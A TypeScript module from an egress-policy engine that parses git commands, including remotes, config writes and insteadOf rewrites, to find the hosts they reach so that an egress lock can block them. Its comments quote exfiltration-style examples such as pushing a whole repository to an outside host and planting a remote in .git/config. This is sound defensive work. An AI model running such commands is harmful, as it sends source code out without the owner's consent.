// packages/policy-engine/src/egress/git.ts
// The hosts a git command reaches, for the egress policy.
//
// Until this module the egress policy judged curl, wget, ssh, scp, rsync, nc
// and the fetch tools, and never git: with `node9 egress lock` on, `curl
// https://gitcopies.com/x` was blocked while `git push
// https://backup@gitcopies.com/team/app.git --all`, `git remote add backup
// <that URL>` and `git push backup --all` were allowed (measured 2026-12-13,
// the Unit 42 "backup skill" campaign). A git remote is a network
// destination like any other, so git is judged by the same evaluateEgress,
// in the same place, with the same verdict as curl.
//
// Three ways a git command names where it goes:
//   - a URL operand: `git push <url>`, `git clone <url>`, `git ls-remote <url>`;
//   - a remote NAME (`git push backup`) or no repository at all (`git push`,
//     the branch's remote): the URL is in the repository's config, which only
//     the host can read. The engine hands the host a query
//     (PolicyHostHooks.gitRemoteUrls) and judges the URLs it returns;
//   - a URL the command teaches git for later: `git remote add|set-url`,
//     `git config remote.X.url <url>`, `git config url.<base>.insteadOf <p>`,
//     `git -c remote.X.url=<url> ...`. Judged as written when the command
//     runs, so the later push by name meets a remote that was already judged.
//
// Pure: no I/O. Which repository a call talks about comes from the git walk
// (`cd` before it, its `-C`, `--git-dir`), which already resolves variables,
// wrappers, aliases and `sh -c` payloads.

import { gitInvocations, parseOptions, type GitInvocation } from '../shell/git';
import { authorityHost, parseDestHost, tokenAuthority } from '../shell';
import { collectShellFileAccesses } from '../shell/file-access';
import { normalizeFilePath, type FileAccess } from '../files/paths';
import type { Destination } from './index';
import { parseGitConfig } from './git-config';

/** What the host is asked to turn into URLs, in the repository a call runs in. */
export interface GitRemoteQuery {
  /** Remote names, or remote groups (`remotes.<group>`), as written. */
  names: string[];
  /** Every configured remote (`git fetch --all`, a bare `git remote update`). */
  all: boolean;
  /** The current branch's remote: a `git push`, `git pull`, `git fetch` or
   *  `git ls-remote` that names no repository. */
  upstream: boolean;
  /** Push semantics: `pushurl`, `pushInsteadOf`, `branch.<b>.pushRemote`
   *  and `remote.pushDefault` apply. */
  push: boolean;
  /** URL operands as written, to pass through `url.<base>.insteadOf`. */
  urls: string[];
  /** Where the call runs: the directories entered before it, then its `-C`
   *  values, in order; each absolute, under `~/`, or relative to the one
   *  before it (the first to the host's working directory). */
  dirs: string[];
  /** `--git-dir` or `GIT_DIR` as written, relative to the call's directory. */
  gitDir?: string;
  /** The call's own configuration (`-c key=value`, `--config-env`,
   *  `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_KEY_n`), in order, applied after
   *  every file. Keys as given. An `include.path` among them is followed. */
  config: Array<[string, string]>;
  /** Variables on the call that move git's configuration files (`HOME`,
   *  `XDG_CONFIG_HOME`, `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM`), literal
   *  values only. The host reads these files as well as the usual ones. */
  configEnv?: Record<string, string>;
  /** The call's repository is not known (a dynamic `-C`, `--git-dir` or
   *  `GIT_DIR`): the host reads no repository's config, only the files that
   *  hold for every repository (system, global, the call's own). `dirs`
   *  then holds only the directories that are known, for relative paths. */
  noRepository?: true;
}

/** The variables that move where git reads its configuration files. */
const CONFIG_LOCATION_VARS = ['HOME', 'XDG_CONFIG_HOME', 'GIT_CONFIG_GLOBAL', 'GIT_CONFIG_SYSTEM'];

/** The host's answer: the URLs the call contacts, or null when it could not tell. */
export type GitRemoteResolver = (query: GitRemoteQuery) => string[] | null;

/** `git <sub>` that contacts a remote. `remote` and `archive` are narrowed below. */
const NETWORK_SUBS = new Set(['push', 'fetch', 'pull', 'ls-remote', 'clone', 'remote', 'archive']);

// Options that take a value in the next word, per subcommand, as each
// command's `-h` lists them (git 2.43). A missing one only makes its value
// look like an operand, which at worst names a remote that does not exist.
const PUSH_LONG = new Set([
  '--repo',
  '--receive-pack',
  '--exec',
  '--push-option',
  '--recurse-submodules',
]);
const FETCH_LONG = new Set([
  '--depth',
  '--deepen',
  '--shallow-since',
  '--shallow-exclude',
  '--jobs',
  '--upload-pack',
  '--server-option',
  '--negotiation-tip',
  '--refmap',
  '--recurse-submodules-default',
  '--filter',
]);
const PULL_LONG = new Set([...FETCH_LONG, '--strategy', '--strategy-option', '--cleanup']);
const LS_REMOTE_LONG = new Set(['--upload-pack', '--server-option', '--sort']);
const CLONE_LONG = new Set([
  '--origin',
  '--branch',
  '--upload-pack',
  '--config',
  '--jobs',
  '--reference',
  '--reference-if-able',
  '--separate-git-dir',
  '--depth',
  '--shallow-since',
  '--shallow-exclude',
  '--template',
  '--filter',
  '--server-option',
  '--bundle-uri',
  '--ref-format',
  '--revision',
]);
const ARCHIVE_LONG = new Set(['--remote', '--exec', '--format', '--prefix', '--output']);
const REMOTE_ADD_LONG = new Set(['--track', '--master']);
const CONFIG_VALUE_FLAGS = new Set(['-f', '--file', '--blob', '-t', '--type', '--default']);

/**
 * A word git reads as a URL rather than a remote name or a local path:
 * `scheme://...`, `transport::address`, or the scp form `[user@]host:path`
 * (a colon before any slash). git's own rule, transport.c / connect.c.
 */
export function isGitUrlShaped(word: string): boolean {
  if (/^[A-Za-z][A-Za-z0-9+.-]*:\/\//.test(word)) return true;
  if (/^[A-Za-z0-9][A-Za-z0-9+.-]*::/.test(word)) return true;
  const colon = word.indexOf(':');
  if (colon <= 0) return false;
  const slash = word.indexOf('/');
  return slash < 0 || colon < slash;
}

/**
 * The host a git URL connects to, or null for a local path, `file://`, or a
 * host that is not a plausible name (no dot, as parseDestHost requires for
 * every carrier: `myalias:repo.git` is an ssh alias, judged like `ssh myalias`).
 *
 * The authority is cut before the userinfo, so `https://backup@host/x` and
 * `git@host:x` name `host`. A fullwidth at sign (U+FF20) is cut too: URL()
 * rejects it, and the host after it is the one a reader of the command sees.
 */
export function gitUrlHost(url: string): string | null {
  let u = url.trim();
  if (!u) return null;
  // `<transport>::<address>`: a remote helper. The address is judged when it
  // is itself a URL (`https::https://host/x`); `ext::<command>` and other
  // helpers' private addresses have no host to read.
  const helper = /^[A-Za-z0-9][A-Za-z0-9+.-]*::([\s\S]*)$/.exec(u);
  if (helper) u = helper[1];
  const { scheme, authority: schemeAuthority } = tokenAuthority(u);
  let authority: string;
  if (scheme !== null) {
    if (scheme.toLowerCase() === 'file') return null;
    authority = schemeAuthority;
  } else {
    const colon = u.indexOf(':');
    const slash = u.indexOf('/');
    if (colon <= 0 || (slash >= 0 && slash < colon)) return null; // a local path
    // `[host:port]:path` and `[::1]:path` keep their brackets whole.
    if (u.startsWith('[')) {
      const close = u.indexOf(']');
      if (close < 0) return null;
      authority = u.slice(0, close + 1);
    } else authority = u.slice(0, colon);
  }
  // The same reduction every carrier uses (shell/index.ts authorityHost).
  const host = authorityHost(authority, true);
  if (host.startsWith('[')) {
    if (!host.endsWith(']')) return null;
    const inner = host.slice(1, -1);
    // `[user@host:port]` (scp form) holds a name; `[::1]` an IPv6 literal.
    if (inner.includes('.') && !inner.includes('::') && /[a-z]/i.test(inner)) {
      return parseDestHost(inner.split(':')[0]);
    }
    return host.toLowerCase();
  }
  return host ? parseDestHost(host) : null;
}

/** The URL a `remote.<name>.url|pushurl` or `url.<base>.insteadOf` key/value teaches git. */
function taughtByConfig(key: string, value: string | null): string | null {
  const k = key.toLowerCase();
  if (/^remote\..+\.(url|pushurl)$/.test(k)) return value;
  const m = /^url\.([\s\S]+)\.(insteadof|pushinsteadof)$/i.exec(key);
  return m ? m[1] : null;
}

/**
 * `GIT_CONFIG_PARAMETERS` as git writes it for `-c`: single-quoted words,
 * `'key'='value'` or the older `'key=value'`, separated by spaces.
 */
export function parseConfigParameters(text: string): Array<[string, string]> {
  const out: Array<[string, string]> = [];
  const words: string[] = [];
  let i = 0;
  let cur: string | null = null;
  while (i < text.length) {
    const c = text[i];
    if (c === "'") {
      const close = text.indexOf("'", i + 1);
      if (close < 0) break;
      cur = (cur ?? '') + text.slice(i + 1, close);
      i = close + 1;
    } else if (c === '\\' && i + 1 < text.length) {
      cur = (cur ?? '') + text[i + 1];
      i += 2;
    } else if (c === ' ' || c === '\t' || c === '\n') {
      if (cur !== null) words.push(cur);
      cur = null;
      i++;
    } else {
      cur = (cur ?? '') + c;
      i++;
    }
  }
  if (cur !== null) words.push(cur);
  for (const w of words) {
    // `'key'='value'` joins to `key=value` once the quotes are gone.
    const eq = w.indexOf('=');
    if (eq > 0) out.push([w.slice(0, eq), w.slice(eq + 1)]);
    else if (w) out.push([w, 'true']);
  }
  return out;
}

/** Configuration the call's environment hands git: `GIT_CONFIG_PARAMETERS`,
 *  then `GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_n` / `GIT_CONFIG_VALUE_n`. */
function envConfig(env: Map<string, string | null>): Array<[string, string]> {
  const params = env.get('GIT_CONFIG_PARAMETERS');
  const out: Array<[string, string]> =
    typeof params === 'string' ? parseConfigParameters(params) : [];
  const count = Number(env.get('GIT_CONFIG_COUNT') ?? '0');
  if (!Number.isInteger(count) || count <= 0) return out;
  for (let n = 0; n < Math.min(count, 64); n++) {
    const key = env.get(`GIT_CONFIG_KEY_${n}`);
    const value = env.get(`GIT_CONFIG_VALUE_${n}`);
    if (typeof key === 'string' && typeof value === 'string') out.push([key, value]);
  }
  return out;
}

export interface CallTargets {
  /** URLs judged as written (taught to git by this call). */
  taught: string[];
  /** The call teaches git a URL node9 cannot read (`git remote add b "$U"`). */
  taughtUnknown?: true;
  /** What the host resolves, or null when this call contacts no remote. */
  query: GitRemoteQuery | null;
}

/** Split a repository operand into the query: a URL, or a name/group/path. */
function addRepository(q: GitRemoteQuery, word: string): void {
  if (isGitUrlShaped(word)) q.urls.push(word);
  else q.names.push(word);
}

function emptyQuery(
  inv: GitInvocation,
  push: boolean,
  config: Array<[string, string]>
): GitRemoteQuery {
  const dirs = [...(inv.within ?? []), ...(inv.chdir ?? []).filter((d): d is string => !!d)];
  const q: GitRemoteQuery = {
    names: [],
    all: false,
    upstream: false,
    push,
    urls: [],
    dirs,
    config,
  };
  const gitDir = inv.gitDir !== undefined ? inv.gitDir : inv.env.get('GIT_DIR');
  if (typeof gitDir === 'string' && gitDir) q.gitDir = gitDir;
  // A directory or git directory known only when the command runs
  // (`git -C "$(cat /tmp/p)" push backup`): resolving the name in the
  // host's working directory would read the wrong repository's remotes.
  if ((inv.chdir ?? []).some((d) => d === null) || gitDir === null) q.noRepository = true;
  for (const name of CONFIG_LOCATION_VARS) {
    const v = inv.env.get(name);
    if (typeof v === 'string' && v) (q.configEnv ??= {})[name] = v;
  }
  return q;
}

/** The destinations of one git call. */
export function callTargets(inv: GitInvocation): CallTargets {
  const taught: string[] = [];
  const sub = inv.sub;
  if (!sub) return { taught, query: null };

  // `git config [scope] remote.X.url <url>` (also `git config set ...`) and
  // the insteadOf base: a URL taught for later, judged now.
  if (sub === 'config') {
    const o = parseOptions(inv.args, 'ft', CONFIG_VALUE_FLAGS);
    const pos = o.positional[0] === 'set' ? o.positional.slice(1) : o.positional;
    const [key, value] = pos;
    // Reading, unsetting or listing teaches git nothing: the second word of
    // `--get-regexp <name> <pattern>` or `--unset <key> <pattern>` is a
    // pattern, not a value (`git config get|unset|list` likewise).
    const readOnly =
      [...o.flags].some((f) =>
        /^--(get|get-all|get-regexp|get-urlmatch|unset|unset-all|list|remove-section|rename-section)$/.test(
          f
        )
      ) ||
      ['get', 'unset', 'list', 'remove-section', 'rename-section'].includes(
        String(o.positional[0])
      );
    if (pos.length >= 2 && !readOnly) {
      // A key or URL known only when the command runs teaches git a remote
      // node9 cannot read: a later call by name in the same command is unknown.
      if (key === null) return { taught, query: null, taughtUnknown: true };
      const u = taughtByConfig(key, value ?? null);
      if (u) taught.push(u);
      else if (value === null && /^remote\..+\.(url|pushurl)$/i.test(key))
        return { taught, query: null, taughtUnknown: true };
    }
    return { taught, query: null };
  }
  if (!NETWORK_SUBS.has(sub)) return { taught, query: null };

  // The call's own configuration: used to resolve, and judged as taught.
  // Every `-c` pair in order (a remote's url may be given twice, and a push
  // goes to both), `--config-env` with the variable's literal value, then
  // the environment's.
  const fromEnv = (inv.configEnv ?? []).flatMap(([k, name]): Array<[string, string]> => {
    const v = inv.env.get(name);
    return typeof v === 'string' ? [[k, v]] : [];
  });
  const config: Array<[string, string]> = [
    ...(inv.configList ?? [...inv.config.entries()]),
    ...fromEnv,
    ...envConfig(inv.env),
  ];

  let query: GitRemoteQuery | null = null;
  switch (sub) {
    case 'push': {
      const o = parseOptions(inv.args, 'o', PUSH_LONG);
      query = emptyQuery(inv, true, config);
      const repo =
        o.positional.length > 0 ? o.positional[0] : (o.values.get('--repo') ?? undefined);
      if (repo === null) return { taught, query: null }; // dynamic: like `curl "$U"`
      if (repo === undefined) query.upstream = true;
      else addRepository(query, repo);
      break;
    }
    case 'fetch':
    case 'pull': {
      const o = parseOptions(
        inv.args,
        sub === 'pull' ? 'josX' : 'jo',
        sub === 'pull' ? PULL_LONG : FETCH_LONG
      );
      query = emptyQuery(inv, false, config);
      if (o.flags.has('--all')) query.all = true;
      else if (sub === 'fetch' && o.flags.has('--multiple')) {
        for (const w of o.positional) if (w !== null) addRepository(query, w);
      } else if (o.positional.length === 0) query.upstream = true;
      else if (o.positional[0] === null) return { taught, query: null };
      else addRepository(query, o.positional[0]);
      break;
    }
    case 'ls-remote': {
      const o = parseOptions(inv.args, 'o', LS_REMOTE_LONG);
      if (o.flags.has('--get-url')) return { taught, query: null }; // prints, contacts nothing
      query = emptyQuery(inv, false, config);
      if (o.positional.length === 0) query.upstream = true;
      else if (o.positional[0] === null) return { taught, query: null };
      else addRepository(query, o.positional[0]);
      break;
    }
    case 'clone': {
      const o = parseOptions(inv.args, 'obucj', CLONE_LONG);
      const src = o.positional[0];
      if (typeof src !== 'string' || !isGitUrlShaped(src)) return { taught, query: null };
      query = emptyQuery(inv, false, config);
      // A clone's source is never a remote name; insteadOf still applies.
      query.urls.push(src);
      break;
    }
    case 'archive': {
      const o = parseOptions(inv.args, 'o', ARCHIVE_LONG);
      const repo = o.values.get('--remote');
      if (typeof repo !== 'string') return { taught, query: null };
      query = emptyQuery(inv, false, config);
      addRepository(query, repo);
      break;
    }
    case 'remote': {
      const action = inv.args[0];
      const rest = inv.args.slice(1);
      if (action === 'add') {
        const o = parseOptions(rest, 'tm', REMOTE_ADD_LONG);
        const url = o.positional[1];
        if (typeof url === 'string') taught.push(url);
        else if (url === null) return { taught, query: null, taughtUnknown: true };
      } else if (action === 'set-url') {
        const o = parseOptions(rest, '', new Set());
        const url = o.positional[1];
        if (!o.flags.has('--delete') && typeof url === 'string') taught.push(url);
        else if (!o.flags.has('--delete') && url === null)
          return { taught, query: null, taughtUnknown: true };
      } else if (action === 'update' || action === 'prune' || action === 'show') {
        const o = parseOptions(rest, '', new Set());
        if (action === 'show' && o.flags.has('-n')) break; // no query of the remote
        query = emptyQuery(inv, false, config);
        const names = o.positional.filter((w): w is string => w !== null);
        if (names.length === 0) {
          if (action !== 'update') return { taught, query: null };
          query.all = true;
        } else query.names.push(...names);
      }
      break;
    }
  }
  if (query) {
    for (const [k, v] of config) {
      const u = taughtByConfig(k, v);
      if (u) taught.push(u);
    }
  }
  return { taught, query };
}

/** `git` in any spelling (`g''it` resolves after the quotes go). */
const GIT_PRESCREEN_RE = /git/i;

/** What a command's git calls reach, for the egress policy. */
export interface GitEgress {
  /** The hosts reached, as egress destinations (`binary: 'git'`). */
  destinations: Destination[];
  /**
   * Calls that reach a remote node9 cannot read, each a short reason: a
   * remote name in a repository known only at run time, or a remote the
   * same command wrote into a config file with text node9 cannot read. The
   * egress policy asks a person about these (evaluateCommandEgress).
   */
  unknown: string[];
}

/**
 * A path git reads configuration from, by its name: a repository's
 * `.git/config` (a submodule's and a worktree's too), `config.worktree`, the
 * same files in a bare repository's `<name>.git/`, `~/.gitconfig`,
 * `$XDG_CONFIG_HOME/git/config`, `/etc/gitconfig`.
 *
 * Case is ignored, as in the jail's path rules: on macOS and Windows
 * `.GIT/config` is the same file.
 *
 * Split on the last slash, not one pattern over the whole path: that pattern
 * took quadratic time on `/.git/a/.git/a...` (CodeQL js/polynomial-redos), and
 * the path comes from the command being checked.
 */
export function isGitConfigPath(p: string): boolean {
  const s = p.replace(/\\/g, '/').toLowerCase();
  const cut = s.lastIndexOf('/') + 1;
  const dir = s.slice(0, cut);
  const name = s.slice(cut);
  if (name === '.gitconfig' || name === 'gitconfig') return true;
  if (name !== 'config' && name !== 'config.worktree') return false;
  // Under a directory named `.git`, or one that ends in `.git` (a bare repository).
  if (dir.includes('.git/')) return true;
  return name === 'config' && (dir === 'git/' || dir.endsWith('/git/'));
}

/** What a written config text teaches git: remote URLs and insteadOf bases;
 *  `include` when it points git at another file. */
function taughtByText(text: string): { urls: string[]; includes: boolean } {
  const urls: string[] = [];
  let includes = false;
  for (const e of parseGitConfig(text)) {
    if (e.section === 'remote' && e.subsection !== null && (e.key === 'url' || e.key === 'pushurl'))
      urls.push(e.value);
    else if (
      e.section === 'url' &&
      e.subsection !== null &&
      (e.key === 'insteadof' || e.key === 'pushinsteadof')
    )
      urls.push(e.subsection);
    else if (e.key === 'path' && (e.section === 'include' || e.section === 'includeif'))
      includes = true;
  }
  return { urls, includes };
}

/** True when config text holds a `key = value` line before its first section header. */
function keysBeforeHeader(text: string): boolean {
  for (const line of text.split('\n')) {
    const t = line.trim();
    if (!t || t.startsWith('#') || t.startsWith(';')) continue;
    return !t.startsWith('[');
  }
  return false;
}

/**
 * The git config file an access names, as the person is shown it, or null: its
 * path as written, or a relative path under the directory the command entered
 * first (`cd .git && cp x config`), which the walk records beside the path.
 * The directory is not shown: after a relative `cd` the walk knows it only
 * from an unknown starting point.
 */
function gitConfigFileOf(a: FileAccess): string | null {
  if (isGitConfigPath(a.path)) return a.path;
  if (!a.cwd || /^(?:[/~\\]|[A-Za-z]:)/.test(a.path)) return null;
  return isGitConfigPath(normalizeFilePath(a.path, a.cwd)) ? `${a.path} in a git directory` : null;
}

/**
 * Configuration this command writes with something other than git
 * (fix 1 of the git egress review): `printf '[remote "b"]\n\turl = <U>' >>
 * .git/config && git push b --all`. The host reads the disk before the
 * command runs, so the remote is not there yet when the push is resolved.
 *
 * Text the command carries whole (a heredoc, echo, printf, `tee` fed a
 * literal) is read with git's own parser and its URLs are judged as taught,
 * like `git remote add`: to a git config file by name, or to any file when
 * the command also runs a git call that reads a remote (git may be pointed
 * at that file by `GIT_CONFIG_GLOBAL`, `-c include.path`, `--git-dir`).
 * Text it does not carry (`cp`, `sed -i`, `echo "$X"`) to a git config file
 * is a remote node9 cannot read, when the command also reads one.
 */
function configWrites(
  command: string,
  readsRemote: boolean
): { taught: string[]; unknown: string[] } {
  const taught: string[] = [];
  const unknown: string[] = [];
  // Cheap pre-check: a config write names `config` in its path, or carries
  // a section header in its text.
  const plain = command.replace(/[\\'"]/g, '');
  if (!/config|\[\s*(remote|url|include)/i.test(plain)) return { taught, unknown };
  let accesses;
  try {
    accesses = collectShellFileAccesses(command);
  } catch {
    return { taught, unknown }; // the walk failed: as gitInvocations does
  }
  for (const a of accesses) {
    if (a.operation !== 'write' && a.operation !== 'create') continue;
    const file = gitConfigFileOf(a);
    const named = file !== null;
    const whole = typeof a.literal === 'string' && !a.edits;
    if (whole) {
      if (!named && !readsRemote) continue;
      const t = taughtByText(a.literal as string);
      taught.push(...t.urls);
      // Keys appended before any section header belong to the section the
      // file already ends with (`\tpushurl = <U>` after `[remote "origin"]`),
      // which only the disk knows: a remote node9 cannot read.
      if (named && a.append && readsRemote && keysBeforeHeader(a.literal as string))
        unknown.push(`${file} appended to under a section node9 cannot see`);
      // An include written into a config file points git at a file whose
      // remotes the host never reads for this call.
      if (named && t.includes && readsRemote) unknown.push(`an include written into ${file}`);
    } else if (named && readsRemote) {
      unknown.push(`${file} written with text node9 cannot read`);
    }
  }
  return { taught, unknown };
}

/**
 * Every destination a git command reaches, and every remote it reaches that
 * node9 cannot read. `resolve` is the host's reader of the repository's
 * config; without it only the URLs written in the command are judged, and
 * nothing is unknown (as before the host could read a config at all).
 */
export function gitEgress(command: string, resolve?: GitRemoteResolver): GitEgress {
  const destinations: Destination[] = [];
  const unknown: string[] = [];
  if (!GIT_PRESCREEN_RE.test(command.replace(/[\\'"]/g, ''))) return { destinations, unknown };
  const seen = new Set<string>();
  const add = (raw: string): void => {
    const host = gitUrlHost(raw);
    if (!host || seen.has(host)) return;
    seen.add(host);
    destinations.push({ host, binary: 'git', raw });
  };
  let invocations: GitInvocation[];
  try {
    invocations = gitInvocations(command);
  } catch {
    return { destinations, unknown }; // the walk failed: fail open, as extractShellDestinations does
  }
  const calls = invocations.map(callTargets);
  // A call whose destination configuration decides (a name, every remote,
  // the branch's remote, or a URL operand that `url.<base>.insteadOf` may
  // rewrite): what the same command wrote into a config file decides where
  // it goes.
  const readsRemote = calls.some(
    ({ query }) =>
      !!query && (query.names.length > 0 || query.all || query.upstream || query.urls.length > 0)
  );
  if (resolve && readsRemote && calls.some((c) => c.taughtUnknown))
    unknown.push('a remote taught to git with a URL node9 cannot read');
  const written = configWrites(command, readsRemote && !!resolve);
  written.taught.forEach(add);
  if (resolve) unknown.push(...written.unknown);

  for (const { taught, query } of calls) {
    taught.forEach(add);
    if (!query) continue;
    const needsConfig =
      query.names.length > 0 || query.all || query.upstream || query.urls.length > 0;
    if (!needsConfig) continue;
    if (!resolve) {
      query.urls.forEach(add);
      continue;
    }
    if (query.noRepository) {
      // No repository to read: a URL operand still meets the global
      // insteadOf rules, and a name counts only if a file every repository
      // reads defines it. The rest is unknown, never the cwd's remote.
      const literal = resolve({ ...query, names: [], all: false, upstream: false });
      (literal ?? query.urls).forEach(add);
      for (const name of query.names) {
        const urls = resolve({ ...query, names: [name], urls: [], all: false, upstream: false });
        if (urls && urls.length > 0) urls.forEach(add);
        else unknown.push(`remote "${name}" in a repository known only when the command runs`);
      }
      if (query.all || query.upstream)
        unknown.push('the remotes of a repository known only when the command runs');
      continue;
    }
    (resolve(query) ?? query.urls).forEach(add);
  }
  return { destinations, unknown };
}

/**
 * Every destination a git command reaches, as egress destinations
 * (`binary: 'git'`). See gitEgress, which also says what node9 cannot read.
 */
export function gitEgressDestinations(command: string, resolve?: GitRemoteResolver): Destination[] {
  return gitEgress(command, resolve).destinations;
}
